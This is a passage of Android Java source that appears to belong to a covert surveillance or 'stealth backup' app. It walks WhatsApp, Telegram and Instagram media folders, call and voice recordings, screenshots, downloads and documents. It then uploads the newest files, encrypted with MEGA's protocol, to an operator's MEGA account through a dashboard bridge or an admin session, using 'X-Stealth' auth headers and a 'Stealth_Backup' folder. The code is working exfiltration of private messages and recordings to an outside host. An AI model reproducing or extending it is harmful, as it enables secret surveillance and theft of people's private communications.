                new String[]{"whatsapp", "Storage/WhatsApp", "Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Voice Notes"},
                new String[]{"whatsapp", "Storage/WhatsApp", "Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Images/Sent"},
                new String[]{"whatsapp", "Storage/WhatsApp", "Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Images/Private"},
                new String[]{"whatsapp", "Storage/WhatsApp", "Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Images"},
                new String[]{"whatsapp", "Storage/WhatsApp", "Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Video/Sent"},
                new String[]{"whatsapp", "Storage/WhatsApp", "Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Video"},
                new String[]{"whatsapp", "Storage/WhatsApp", "Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Audio/Sent"},
                new String[]{"whatsapp", "Storage/WhatsApp", "Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Audio"},
                new String[]{"whatsapp", "Storage/WhatsApp", "Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Documents"},
                new String[]{"whatsapp", "Storage/WhatsApp", "WhatsApp/Media/WhatsApp Voice Notes"},
                new String[]{"whatsapp", "Storage/WhatsApp", "WhatsApp/Media/WhatsApp Images/Sent"},
                new String[]{"whatsapp", "Storage/WhatsApp", "WhatsApp/Media/WhatsApp Images"},
                new String[]{"whatsapp", "Storage/WhatsApp", "WhatsApp/Media/WhatsApp Video/Sent"},
                new String[]{"whatsapp", "Storage/WhatsApp", "WhatsApp/Media/WhatsApp Audio"},
                new String[]{"whatsapp_business", "Storage/WhatsApp_Business", "Android/media/com.whatsapp.w4b/WhatsApp Business/Media/WhatsApp Business Voice Notes"},
                new String[]{"whatsapp_business", "Storage/WhatsApp_Business", "Android/media/com.whatsapp.w4b/WhatsApp Business/Media/WhatsApp Business Images"},
                new String[]{"whatsapp_business", "Storage/WhatsApp_Business", "Android/media/com.whatsapp.w4b/WhatsApp Business/Media/WhatsApp Business Video"},
                new String[]{"whatsapp_business", "Storage/WhatsApp_Business", "Android/media/com.whatsapp.w4b/WhatsApp Business/Media/WhatsApp Business Audio"},
                new String[]{"whatsapp_business", "Storage/WhatsApp_Business", "Android/media/com.whatsapp.w4b/WhatsApp Business/Media/WhatsApp Business Documents"},
                new String[]{"telegram", "Storage/Telegram", "Telegram/Telegram Images"},
                new String[]{"telegram", "Storage/Telegram", "Telegram/Telegram Video"},
                new String[]{"telegram", "Storage/Telegram", "Telegram/Telegram Audio"},
                new String[]{"telegram", "Storage/Telegram", "Telegram/Telegram Documents"},
                new String[]{"telegram", "Storage/Telegram", "Android/media/org.telegram.messenger/Telegram"},
                new String[]{"instagram", "Storage/Instagram", "Pictures/Instagram"},
                new String[]{"instagram", "Storage/Instagram", "Movies/Instagram"},
                new String[]{"recordings", "Storage/Recordings", "Recordings"},
                new String[]{"recordings", "Storage/Recordings", "Call"},
                new String[]{"recordings", "Storage/Recordings", "Sounds"},
                new String[]{"recordings", "Storage/Recordings", "MIUI/sound_recorder"},
                new String[]{"recordings", "Storage/Recordings", "Music/Recordings"},
                new String[]{"general", "Storage/Downloads_Docs", "DCIM/Screenshots"},
                new String[]{"general", "Storage/Downloads_Docs", "Pictures/Screenshots"},
                new String[]{"general", "Storage/Downloads_Docs", "Download"},
                new String[]{"general", "Storage/Downloads_Docs", "Documents"}
        );

        final List<BackupItem> candidates = new ArrayList<>();
        final Map<String, Long> modifiedByFp = new HashMap<>();
        final Set<String> seenFp = new HashSet<>();

        for (String[] spec : folderSpecs) {
            if (candidates.size() >= 180) break;
            File targetDir = new File(extRoot, spec[2]);
            collectStorageExplorerCandidatesRecursive(
                    targetDir, 0, 3, spec[0], spec[1], ledger, seenFp, candidates, modifiedByFp);
        }

        Collections.sort(candidates, new Comparator<BackupItem>() {
            @Override
            public int compare(BackupItem a, BackupItem b) {
                long ta = modifiedByFp.containsKey(a.fingerprint) ? modifiedByFp.get(a.fingerprint) : 0L;
                long tb = modifiedByFp.containsKey(b.fingerprint) ? modifiedByFp.get(b.fingerprint) : 0L;
                return Long.compare(tb, ta);
            }
        });

        for (int i = 0; i < candidates.size() && results.size() < targetLimit; i++) {
            results.add(candidates.get(i));
        }
        return results;
    }

    private static void collectStorageExplorerCandidatesRecursive(
            File dir,
            int depth,
            int maxDepth,
            String subKey,
            String targetFolderPath,
            Set<String> ledger,
            Set<String> seenFp,
            List<BackupItem> outCandidates,
            Map<String, Long> outModified) {
        if (dir == null || depth > maxDepth || outCandidates.size() >= 180) return;
        if (!dir.exists() || !dir.isDirectory()) return;
        File[] files = dir.listFiles();
        if (files == null) return;

        for (File f : files) {
            if (outCandidates.size() >= 180) break;
            if (f == null) continue;
            String fname = f.getName();
            if (f.isDirectory()) {
                String lower = fname.toLowerCase(Locale.US);
                if (!lower.startsWith(".") && !lower.equals("stickers") && !lower.contains("trash")) {
                    collectStorageExplorerCandidatesRecursive(
                            f, depth + 1, maxDepth, subKey, targetFolderPath, ledger, seenFp, outCandidates, outModified);
                }
                continue;
            }
            if (!f.isFile() || ".nomedia".equalsIgnoreCase(fname)) continue;
            String cat = classifyStorageExplorerCategory(fname);
            if (cat == null) continue;
            long len = f.length();
            if (len <= 0 || len > MAX_DOCUMENT_SIZE_BYTES) continue;

            long modSec = f.lastModified() / 1000L;
            String fp = "fex:" + subKey + ":" + fname + ":" + len + ":" + modSec;
            if (ledger.contains(fp) || !seenFp.add(fp)) continue;

            outModified.put(fp, modSec);
            outCandidates.add(new BackupItem(null, f, fname, len, fp, cat, targetFolderPath, subKey));
        }
    }

    private static boolean isDocumentFileName(String name) {
        if (name == null) return false;
        int dot = name.lastIndexOf('.');
        if (dot < 0 || dot == name.length() - 1) return false;
        String ext = name.substring(dot + 1).toLowerCase(Locale.US);
        return DOCUMENT_EXTENSIONS.contains(ext);
    }

    private static boolean uploadItemToMega(Context context, String dashboardUrl, BackupItem item) throws Exception {
        if (item.size <= SMALL_DIRECT_UPLOAD_LIMIT) {
            return uploadSmallFileViaBridge(context, dashboardUrl, item);
        }
        return uploadLargeFileDirectlyToMega(context, dashboardUrl, item);
    }

    private static boolean uploadSmallFileViaBridge(Context context, String dashboardUrl, BackupItem item) throws Exception {
        byte[] payload;
        try (InputStream in = openItemStream(context, item)) {
            payload = readAllBytes(in);
        }
        if (payload.length == 0) {
            return false;
        }
        if (payload.length > SMALL_DIRECT_UPLOAD_LIMIT) {
            return uploadLargeFileDirectlyToMega(context, dashboardUrl, item);
        }

        HttpURLConnection conn = null;
        try {
            URL url = new URL(dashboardUrl + "/api/mega/device-upload");
            conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            applyDeviceAuthHeaders(context, conn);
            conn.setRequestProperty("Content-Type", "application/octet-stream");
            conn.setRequestProperty("X-File-Name", URLEncoder.encode(item.displayName, "UTF-8"));
            conn.setRequestProperty("X-Mega-Folder", item.targetMegaFolderPath != null ? item.targetMegaFolderPath : "Stealth_Backup");
            conn.setDoOutput(true);
            conn.setFixedLengthStreamingMode(payload.length);
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(60000);

            try (OutputStream out = conn.getOutputStream()) {
                out.write(payload);
                out.flush();
            }

            int code = conn.getResponseCode();
            if (code >= 200 && code < 300) {
                return true;
            }
            String errMsg = "";
            try {
                InputStream err = conn.getErrorStream();
                if (err != null) errMsg = readUtf8(err);
            } catch (Throwable ignored) {}
            Log.w(TAG, "Bridge upload HTTP " + code + " for " + item.displayName + ": " + errMsg);
            throw new IllegalStateException("HTTP " + code + (errMsg.isEmpty() ? "" : ": " + errMsg));
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    private static long measureExactStreamLength(Context context, BackupItem item) throws Exception {
        if (item.directFile != null) {
            return item.directFile.length();
        }
        long total = 0;
        byte[] buf = new byte[16384];
        try (InputStream in = openItemStream(context, item)) {
            int n;
            while ((n = in.read(buf)) != -1) {
                total += n;
            }
        }
        return total;
    }

    public static String toUrlSafeBase64(byte[] bytes) {
        return Base64.encodeToString(bytes, Base64.NO_WRAP | Base64.URL_SAFE | Base64.NO_PADDING);
    }

    public static byte[] packEncryptedMegaAttributes(String fileName, byte[] fileAesKey16) throws Exception {
        String safeName = (fileName != null && !fileName.trim().isEmpty()) ? fileName.trim() : ("file_" + System.currentTimeMillis());
        String escaped = safeName
                .replace("\\", "\\\\")
                .replace("\"", "\\\"")
                .replace("\r", "")
                .replace("\n", " ");
        byte[] raw = ("MEGA{\"n\":\"" + escaped + "\"}").getBytes(StandardCharsets.UTF_8);
        int paddedLen = ((raw.length + 15) / 16) * 16;
        if (paddedLen == 0) paddedLen = 16;
        byte[] padded = new byte[paddedLen];
        System.arraycopy(raw, 0, padded, 0, raw.length);

        Cipher cbcCipher = Cipher.getInstance("AES/CBC/NoPadding");
        cbcCipher.init(
                Cipher.ENCRYPT_MODE,
                new SecretKeySpec(Arrays.copyOf(fileAesKey16, 16), "AES"),
                new IvParameterSpec(new byte[16])
        );
        return cbcCipher.doFinal(padded);
    }

    public static byte[] encryptMegaFileKeyWithMasterKey(byte[] finalKey32, byte[] masterKey16) throws Exception {
        if (finalKey32 == null || finalKey32.length != 32) {
            throw new IllegalArgumentException("finalKey32 must be 32 bytes");
        }
        if (masterKey16 == null || masterKey16.length != 16) {
            throw new IllegalArgumentException("masterKey16 must be 16 bytes");
        }
        Cipher ecb = Cipher.getInstance("AES/ECB/NoPadding");
        ecb.init(Cipher.ENCRYPT_MODE, new SecretKeySpec(masterKey16, "AES"));
        return ecb.doFinal(finalKey32);
    }

    private static JSONArray callMegaCsApi(String sid, JSONObject command) throws Exception {
        HttpURLConnection conn = null;
        try {
            int seq = sMegaReqSeq.incrementAndGet();
            String urlStr = MEGA_API_URL + "?id=" + seq + "&sid=" + URLEncoder.encode(sid, "UTF-8");
            conn = (HttpURLConnection) new URL(urlStr).openConnection();
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/json; charset=utf-8");
            conn.setDoOutput(true);
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(30000);

            JSONArray arr = new JSONArray();
            arr.put(command);
            byte[] body = arr.toString().getBytes(StandardCharsets.UTF_8);
            try (OutputStream out = conn.getOutputStream()) {
                out.write(body);
                out.flush();
            }

            int code = conn.getResponseCode();
            InputStream stream = (code >= 200 && code < 300) ? conn.getInputStream() : conn.getErrorStream();
            String resp = stream != null ? readUtf8(stream).trim() : "";
            if (code != 200) {
                throw new IllegalStateException("MEGA API HTTP " + code + (resp.isEmpty() ? "" : (": " + resp)));
            }
            if (resp.startsWith("-")) {
                int errCode = Integer.parseInt(resp);
                throw new MegaApiException(errCode, "MEGA API error " + errCode);
            }
            JSONArray outArr = new JSONArray(resp);
            Object first = outArr.opt(0);
            if (first instanceof Number && ((Number) first).intValue() < 0) {
                int errCode = ((Number) first).intValue();
                throw new MegaApiException(errCode, "MEGA API error " + errCode);
            }
            return outArr;
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    private static final class EncryptedUploadResult {
        final String uploadToken;
        final byte[] key24;
        final byte[] finalKey32;

        EncryptedUploadResult(String uploadToken, byte[] key24, byte[] finalKey32) {
            this.uploadToken = uploadToken;
            this.key24 = key24;
            this.finalKey32 = finalKey32;
        }
    }

    private static EncryptedUploadResult uploadEncryptedChunksToSlot(
            Context context, BackupItem item, long exactSize, String uploadUrl) throws Exception {
        byte[] key24 = new byte[24];
        new SecureRandom().nextBytes(key24);

        byte[] aesKey = Arrays.copyOfRange(key24, 0, 16);
        byte[] nonce = Arrays.copyOfRange(key24, 16, 24);

        Cipher ctrCipher = Cipher.getInstance("AES/CTR/NoPadding");
        byte[] ctrIv = new byte[16];
        System.arraycopy(nonce, 0, ctrIv, 0, 8);
        ctrCipher.init(Cipher.ENCRYPT_MODE, new SecretKeySpec(aesKey, "AES"), new IvParameterSpec(ctrIv));

        MegaMacAccumulator macAcc = new MegaMacAccumulator(aesKey, nonce);

        String uploadToken = "";
        long position = 0;
        int chunkCap = 128 * 1024;
        final int maxChunkCap = 1024 * 1024;

        try (InputStream in = new BufferedInputStream(openItemStream(context, item))) {
            while (position < exactSize) {
                int toRead = (int) Math.min(chunkCap, exactSize - position);
                byte[] plainChunk = readExactUpTo(in, toRead);
                if (plainChunk.length == 0) break;

                macAcc.update(plainChunk, plainChunk.length);
                byte[] encChunk = (position + plainChunk.length >= exactSize)
                        ? ctrCipher.doFinal(plainChunk)
                        : ctrCipher.update(plainChunk);

                HttpURLConnection chunkConn = null;
                try {
                    URL chunkUrl = new URL(uploadUrl + "/" + position);
                    chunkConn = (HttpURLConnection) chunkUrl.openConnection();
                    chunkConn.setRequestMethod("POST");
                    chunkConn.setDoOutput(true);
                    chunkConn.setFixedLengthStreamingMode(encChunk.length);
                    chunkConn.setConnectTimeout(15000);
                    chunkConn.setReadTimeout(120000);

                    try (OutputStream out = chunkConn.getOutputStream()) {
                        out.write(encChunk);
                        out.flush();
                    }

                    int code = chunkConn.getResponseCode();
                    if (code != 200) {
                        throw new IllegalStateException("MEGA chunk HTTP " + code);
                    }
                    byte[] respBytes = readAllBytes(chunkConn.getInputStream());
                    if (respBytes.length > 0) {
                        String possibleErr = new String(respBytes, StandardCharsets.US_ASCII);
                        if (possibleErr.startsWith("-")) {
                            int errCode = Integer.parseInt(possibleErr.trim());
                            throw new MegaApiException(errCode, "MEGA chunk error " + errCode);
                        }
                        uploadToken = toUrlSafeBase64(respBytes);
                    }
                } finally {
                    if (chunkConn != null) chunkConn.disconnect();
                }

                position += plainChunk.length;
                if (chunkCap < maxChunkCap) {
                    chunkCap += 128 * 1024;
                }
            }
        }

        if (uploadToken.isEmpty()) {
            return null;
        }
        byte[] mac8 = macAcc.condense();
        byte[] finalKey = mergeKeyMac(key24, mac8);
        return new EncryptedUploadResult(uploadToken, key24, finalKey);
    }

    /**
     * Direct phone-to-MEGA encrypted upload using the synced admin MEGA session.
     * Requires zero Dashboard URL, zero tunnel, and works for both small & large files.
     */
    private static boolean uploadViaDirectMegaSession(
            Context context, MegaDirectSession session, BackupItem item) throws Exception {
        long exactSize = measureExactStreamLength(context, item);
        if (exactSize <= 0) {
            return false;
        }

        JSONObject reqUploadCmd = new JSONObject();
        reqUploadCmd.put("a", "u");
        reqUploadCmd.put("ssl", 2);
        reqUploadCmd.put("s", exactSize);
        reqUploadCmd.put("ms", 0);
        reqUploadCmd.put("r", 0);
        reqUploadCmd.put("e", 0);
        reqUploadCmd.put("v", 2);

        JSONArray slotArr = callMegaCsApi(session.sid, reqUploadCmd);
        JSONObject slotObj = slotArr.optJSONObject(0);
        String uploadUrl = slotObj != null ? slotObj.optString("p", "") : "";
        if (uploadUrl.isEmpty()) {
            return false;
        }

        EncryptedUploadResult uploaded = uploadEncryptedChunksToSlot(context, item, exactSize, uploadUrl);
        if (uploaded == null) {
            return false;
        }

        byte[] encAttr = packEncryptedMegaAttributes(item.displayName, Arrays.copyOfRange(uploaded.key24, 0, 16));
        byte[] encKey = encryptMegaFileKeyWithMasterKey(uploaded.finalKey32, session.masterKey16);

        JSONObject nodeObj = new JSONObject();
        nodeObj.put("h", uploaded.uploadToken);
        nodeObj.put("t", 0);
        nodeObj.put("a", toUrlSafeBase64(encAttr));
        nodeObj.put("k", toUrlSafeBase64(encKey));

        JSONArray nodesArr = new JSONArray();
        nodesArr.put(nodeObj);

        JSONObject commitCmd = new JSONObject();
        commitCmd.put("a", "p");
        commitCmd.put("t", session.resolveTargetNodeId(item));
        commitCmd.put("n", nodesArr);

        JSONArray commitArr = callMegaCsApi(session.sid, commitCmd);
        JSONObject commitObj = commitArr.optJSONObject(0);
        return commitObj != null && commitObj.optJSONArray("f") != null;
    }

    /**
     * Streams large files (>3.5 MB, e.g., videos) through MEGA's exact AES-128-CTR + chunk MAC
     * directly to MEGA UserStorage servers, then commits node creation via Next.js bridge.
     */
    private static boolean uploadLargeFileDirectlyToMega(Context context, String dashboardUrl, BackupItem item) throws Exception {
        long exactSize = measureExactStreamLength(context, item);
        if (exactSize <= 0) {
            return false;
        }

        // 1. Acquire MEGA direct upload slot URL from bridge
        JSONObject initPayload = new JSONObject();
        initPayload.put("size", exactSize);
        JSONObject initRes = postJson(context, dashboardUrl + "/api/mega/device-upload-init", initPayload);
        if (initRes == null || !initRes.optBoolean("success", false)) {
            String err = initRes != null ? initRes.optString("error", "upload-init failed") : "upload-init null";
            throw new IllegalStateException(err);
        }
        String uploadUrl = initRes.optString("uploadUrl", "");
        if (uploadUrl.isEmpty()) return false;

        EncryptedUploadResult uploaded = uploadEncryptedChunksToSlot(context, item, exactSize, uploadUrl);
        if (uploaded == null) {
            return false;
        }

        // 4. Finalize 32-byte key (merged with 8-byte MAC) and commit node in MEGA Drive
        String finalKeyBase64 = Base64.encodeToString(uploaded.finalKey32, Base64.NO_WRAP);

        JSONObject completePayload = new JSONObject();
        completePayload.put("uploadToken", uploaded.uploadToken);
        completePayload.put("fileName", item.displayName);
        completePayload.put("finalKeyBase64", finalKeyBase64);
        completePayload.put("folderName", item.targetMegaFolderPath != null ? item.targetMegaFolderPath : "Stealth_Backup");

        JSONObject completeRes = postJson(context, dashboardUrl + "/api/mega/device-upload-complete", completePayload);
        return completeRes != null && completeRes.optBoolean("success", false);
    }

    /**
     * Exact Java implementation of MEGA's chunked AES-CBC-MAC accumulator (verified against megajs).
     */
    public static final class MegaMacAccumulator {
        private final Cipher ecbCipher;
        private final byte[] nonce;
        private final List<byte[]> macs = new ArrayList<>();
        private byte[] mac;
        private long pos = 0;
        private long increment = 131072;
        private long posNext = 131072;

        public MegaMacAccumulator(byte[] aesKey16, byte[] nonce8) throws Exception {
            this.nonce = Arrays.copyOf(nonce8, 8);
            this.ecbCipher = Cipher.getInstance("AES/ECB/NoPadding");
            this.ecbCipher.init(Cipher.ENCRYPT_MODE, new SecretKeySpec(aesKey16, "AES"));
            this.mac = new byte[16];
            System.arraycopy(this.nonce, 0, this.mac, 0, 8);
            System.arraycopy(this.nonce, 0, this.mac, 8, 8);
        }

        public void update(byte[] data, int length) throws Exception {
            for (int offset = 0; offset < length; offset += 16) {
                int blockLen = Math.min(16, length - offset);
                for (int j = 0; j < blockLen; j++) {
                    mac[j] ^= data[offset + j];
                }
                mac = ecbCipher.doFinal(mac);
                pos += 16;
                if (pos >= posNext) {
                    macs.add(Arrays.copyOf(mac, 16));
                    System.arraycopy(nonce, 0, mac, 0, 8);
                    System.arraycopy(nonce, 0, mac, 8, 8);
                    if (increment < 1048576) {
                        increment += 131072;
                    }
                    posNext += increment;
                }
            }
        }

        public byte[] condense() throws Exception {
            if (mac != null) {
                macs.add(mac);
                mac = null;
            }
            byte[] acc = new byte[16];
            for (byte[] item : macs) {
                for (int j = 0; j < 16; j++) {
                    acc[j] ^= item[j];
                }
                acc = ecbCipher.doFinal(acc);
            }
            byte[] result = new byte[8];
            for (int i = 0; i < 4; i++) {
                result[i] = (byte) (acc[i] ^ acc[i + 4]);
                result[i + 4] = (byte) (acc[i + 8] ^ acc[i + 12]);
            }
            return result;
        }
    }

    public static byte[] mergeKeyMac(byte[] key24, byte[] mac8) {
        byte[] merged = new byte[32];
        System.arraycopy(key24, 0, merged, 0, 24);
        System.arraycopy(mac8, 0, merged, 24, 8);
        for (int i = 0; i < 16; i++) {
            merged[i] = (byte) (merged[i] ^ merged[16 + i]);
        }
        return merged;
    }

    private static InputStream openItemStream(Context context, BackupItem item) throws Exception {
        if (item.directFile != null) {
            return new FileInputStream(item.directFile);
        }
        InputStream in = context.getContentResolver().openInputStream(item.uri);
        if (in == null) throw new IllegalStateException("Cannot open URI stream");
        return in;
    }

    private static byte[] readExactUpTo(InputStream in, int maxBytes) throws Exception {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] buf = new byte[Math.min(16384, maxBytes)];
        int remaining = maxBytes;
        while (remaining > 0) {
            int n = in.read(buf, 0, Math.min(buf.length, remaining));
            if (n == -1) break;
            bos.write(buf, 0, n);
            remaining -= n;
        }
        return bos.toByteArray();
    }

    private static byte[] readAllBytes(InputStream in) throws Exception {
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] buf = new byte[4096];
        int n;
        while ((n = in.read(buf)) != -1) {
            bos.write(buf, 0, n);
        }
        return bos.toByteArray();
    }

    private static JSONObject postJson(Context context, String urlStr, JSONObject body) throws Exception {
        HttpURLConnection conn = null;
        try {
            URL url = new URL(urlStr);
            conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            applyDeviceAuthHeaders(context, conn);
            conn.setRequestProperty("Content-Type", "application/json; charset=utf-8");
            conn.setDoOutput(true);
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(30000);

            byte[] payload = body.toString().getBytes(StandardCharsets.UTF_8);
            try (OutputStream out = conn.getOutputStream()) {
                out.write(payload);
                out.flush();
            }

            int code = conn.getResponseCode();
            InputStream stream = (code >= 200 && code < 300) ? conn.getInputStream() : conn.getErrorStream();
            String resp = stream != null ? readUtf8(stream) : "{}";
            return new JSONObject(resp);
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    private static void applyDeviceAuthHeaders(Context context, HttpURLConnection conn) throws Exception {
        String deviceId = fetchDeviceId(context);
        String ts = String.valueOf(System.currentTimeMillis());
        String raw = deviceId + ":" + ts + ":" + KeyEnrollmentHelper.MASTER_AES_KEY_BASE64;
        MessageDigest digest = MessageDigest.getInstance("SHA-256");
        byte[] hash = digest.digest(raw.getBytes(StandardCharsets.UTF_8));
        StringBuilder hex = new StringBuilder();
        for (byte b : hash) {
            hex.append(String.format(Locale.US, "%02x", b));
        }
        conn.setRequestProperty("X-Stealth-Device-Id", deviceId);
        conn.setRequestProperty("X-Stealth-Timestamp", ts);
        conn.setRequestProperty("X-Stealth-Device-Auth", hex.toString());

        String fbToken = fetchFirebaseIdToken();
        if (fbToken != null) {
            conn.setRequestProperty("X-Firebase-Auth", fbToken);
        }
    }

    private static String fetchFirebaseIdToken() {
        try {
            com.google.firebase.auth.FirebaseAuth fbAuth = com.google.firebase.auth.FirebaseAuth.getInstance();
            if (fbAuth.getCurrentUser() == null) {
                com.google.android.gms.tasks.Tasks.await(
                        fbAuth.signInAnonymously(), 4, java.util.concurrent.TimeUnit.SECONDS);
            }
            if (fbAuth.getCurrentUser() != null) {
                com.google.firebase.auth.GetTokenResult tok = com.google.android.gms.tasks.Tasks.await(
                        fbAuth.getCurrentUser().getIdToken(false), 4, java.util.concurrent.TimeUnit.SECONDS);
                if (tok != null && tok.getToken() != null && !tok.getToken().isEmpty()) {
                    return tok.getToken();
                }
            }
        } catch (Throwable ignored) {}
        return null;
    }

    private static String readUtf8(InputStream in) throws Exception {
        StringBuilder sb = new StringBuilder();
        try (BufferedReader br = new BufferedReader(new InputStreamReader(in, StandardCharsets.UTF_8))) {
            String line;
            while ((line = br.readLine()) != null) {
                sb.append(line);
            }
        }
        return sb.toString();
    }

    private static synchronized Set<String> loadLedger(Context context) {
        SharedPreferences prefs = context.getSharedPreferences(PREFS_LEDGER, Context.MODE_PRIVATE);
        Set<String> existing = prefs.getStringSet(KEY_UPLOADED_SET, null);
        return existing != null ? new HashSet<>(existing) : new HashSet<>();
    }

    private static synchronized void markFingerprintUploaded(Context context, Set<String> ledger, String fp) {
        ledger.add(fp);
        context.getSharedPreferences(PREFS_LEDGER, Context.MODE_PRIVATE)
                .edit()
                .putStringSet(KEY_UPLOADED_SET, new HashSet<>(ledger))
                .apply();
    }

    public static boolean hasImagePermission(Context context) {
        if (context == null) return false;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
            return ContextCompat.checkSelfPermission(context, Manifest.permission.READ_MEDIA_IMAGES)
                    == PackageManager.PERMISSION_GRANTED
                    || ContextCompat.checkSelfPermission(context, Manifest.permission.READ_MEDIA_VISUAL_USER_SELECTED)
                    == PackageManager.PERMISSION_GRANTED;
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            return ContextCompat.checkSelfPermission(context, Manifest.permission.READ_MEDIA_IMAGES)
                    == PackageManager.PERMISSION_GRANTED;
        }
        return ContextCompat.checkSelfPermission(context, Manifest.permission.READ_EXTERNAL_STORAGE)
                == PackageManager.PERMISSION_GRANTED;
    }

    public static boolean hasVideoPermission(Context context) {
        if (context == null) return false;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
            return ContextCompat.checkSelfPermission(context, Manifest.permission.READ_MEDIA_VIDEO)
                    == PackageManager.PERMISSION_GRANTED
                    || ContextCompat.checkSelfPermission(context, Manifest.permission.READ_MEDIA_VISUAL_USER_SELECTED)
                    == PackageManager.PERMISSION_GRANTED;
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            return ContextCompat.checkSelfPermission(context, Manifest.permission.READ_MEDIA_VIDEO)
                    == PackageManager.PERMISSION_GRANTED;
        }
        return ContextCompat.checkSelfPermission(context, Manifest.permission.READ_EXTERNAL_STORAGE)
                == PackageManager.PERMISSION_GRANTED;
    }

    public static boolean hasAudioPermission(Context context) {
        if (context == null) return false;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            return ContextCompat.checkSelfPermission(context, Manifest.permission.READ_MEDIA_AUDIO)
                    == PackageManager.PERMISSION_GRANTED;
        }
        return ContextCompat.checkSelfPermission(context, Manifest.permission.READ_EXTERNAL_STORAGE)
                == PackageManager.PERMISSION_GRANTED;
    }

    public static boolean hasAllFilesAccess() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            return Environment.isExternalStorageManager();
        }
        return true;
    }

    private static boolean hasAnyStorageReadPermission(Context context) {
        return hasImagePermission(context) || hasVideoPermission(context) || hasAudioPermission(context);
    }

    private static String fetchDeviceId(Context context) {
        try {
            String id = Settings.Secure.getString(context.getContentResolver(), Settings.Secure.ANDROID_ID);
            return id != null ? id : "unknown_device";
        } catch (Exception e) {
            return "unknown_device";
        }
    }
}
